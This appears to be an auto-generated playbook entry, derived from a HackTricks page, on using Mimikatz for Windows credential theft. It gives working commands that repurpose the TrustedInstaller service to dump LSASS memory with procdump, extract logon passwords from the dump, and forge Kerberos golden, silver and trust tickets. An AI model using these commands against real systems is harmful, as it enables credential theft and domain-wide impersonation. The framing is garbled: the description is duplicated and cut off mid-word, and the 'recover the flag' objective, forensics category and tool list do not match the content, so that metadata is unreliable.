# Mimikatz

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-38A869EC81E10902`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/stealing-credentials/credentials-mimikatz.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/stealing-credentials/credentials-mimikatz.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

From Windows 8.1 and Windows Server 2012 R2 onwards, significant measures have been implemented to safeguard against credential theft: LM hashes and plain-text passwords are no longer stored in memory to enhance security. A specific registry setting, _HKEY\_LOCAL\_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ must be configured with a DWORD value of 0 to disable Digest Authentication, ensuring "clear-text" passwords are not cached in LSASS. LSA Protection is introduced to shield the Local Security Authority (LSA) process from unauthorized memory reading and code injection. This is achieved by marking the LSASS as a protected process. Activation of L

## Concept

From Windows 8.1 and Windows Server 2012 R2 onwards, significant measures have been implemented to safeguard against credential theft: LM hashes and plain-text passwords are no longer stored in memory to enhance security. A specific registry setting, _HKEY\_LOCAL\_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ must be configured with a DWORD value of 0 to disable Digest Authentication, ensuring "clear-text" passwords are not cached in LSASS. LSA Protection is introduced to shield the Local Security Authority (LSA) process from unauthorized memory reading and code injection. This is achieved by marking the LSASS as a protected process. Activation of L

## Objective

Reproduce the documented solution for Mimikatz and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Counteracting SeDebugPrivilege Removal
- Golden Ticket Creation
- Silver Ticket Creation
- Trust Ticket Creation

## Tools

file, radare2

## Phases

### privilege_escalation: Counteracting SeDebugPrivilege Removal

Administrators typically have SeDebugPrivilege, enabling them to debug programs. This privilege can be restricted to prevent unauthorized memory dumps, a common technique used by attackers to extract credentials from memory. However, even with this privilege removed, the TrustedInstaller account can still perform memory dumps using a customized service configuration: This allows the dumping of the lsass.exe memory to a file, which can then be analyzed on another system to extract credentials:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

**Expected:** # privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords

### analysis: Golden Ticket Creation

A Golden Ticket allows for domain-wide access impersonation. Key command and parameters: Command: kerberos::golden Parameters: /domain: The domain name. /sid: The domain's Security Identifier (SID). /user: The username to impersonate. /krbtgt: The NTLM hash of the domain's KDC service account. /ptt: Directly injects the ticket into memory. /ticket: Saves the ticket for later use. Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### analysis: Silver Ticket Creation

Silver Tickets grant access to specific services. Key command and parameters: Command: Similar to Golden Ticket but targets specific services. Parameters: /service: The service to target (e.g., cifs, http). Other parameters similar to Golden Ticket. Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### analysis: Trust Ticket Creation

Trust Tickets are used for accessing resources across domains by leveraging trust relationships. Key command and parameters: Command: Similar to Golden Ticket but for trust relationships. Parameters: /target: The target domain's FQDN. /rc4: The NTLM hash for the trust account. Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/stealing-credentials/credentials-mimikatz.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/stealing-credentials/credentials-mimikatz.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
